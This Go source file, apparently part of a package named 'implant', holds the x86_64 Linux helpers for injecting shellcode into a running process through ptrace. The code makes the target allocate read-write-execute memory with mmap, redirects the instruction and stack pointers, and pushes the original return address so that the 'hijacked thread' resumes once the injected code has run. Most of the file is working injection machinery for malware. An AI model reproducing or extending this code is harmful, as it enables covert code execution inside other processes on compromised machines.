//go:build linux && amd64
// +build linux,amd64

package implant

import (
	"encoding/binary"
	"fmt"
	"syscall"
)

func setMmapRegsArch(regs *syscall.PtraceRegs, size uint64) {
	regs.Rax = 9             // __NR_mmap on x86_64
	regs.Rdi = 0             // addr = NULL
	regs.Rsi = size
	regs.Rdx = 7             // PROT_READ|PROT_WRITE|PROT_EXEC
	regs.R10 = 0x22          // MAP_PRIVATE|MAP_ANONYMOUS
	regs.R8 = ^uint64(0)    // fd = -1
	regs.R9 = 0              // offset = 0
}

func getRetRegArch(regs *syscall.PtraceRegs) uint64 {
	return regs.Rax
}

func getPCRegArch(regs *syscall.PtraceRegs) uint64 {
	return regs.Rip
}

func setPCRegArch(regs *syscall.PtraceRegs, val uint64) {
	regs.Rip = val
}

func getSPRegArch(regs *syscall.PtraceRegs) uint64 {
	return regs.Rsp
}

func setSPRegArch(regs *syscall.PtraceRegs, val uint64) {
	regs.Rsp = val
}

// prepareReturnArch pushes the interrupted PC onto the stack so shellcode
// that executes `ret` resumes the hijacked thread instead of crashing.
func prepareReturnArch(pid int, regs *syscall.PtraceRegs, origPC uint64) error {
	newSP := (regs.Rsp - 8) &^ 0xF // keep 16-byte alignment
	var ret [8]byte
	binary.LittleEndian.PutUint64(ret[:], origPC)
	if _, err := syscall.PtracePokeData(pid, uintptr(newSP), ret[:]); err != nil {
		return fmt.Errorf("push return address: %w", err)
	}
	regs.Rsp = newSP
	return nil
}
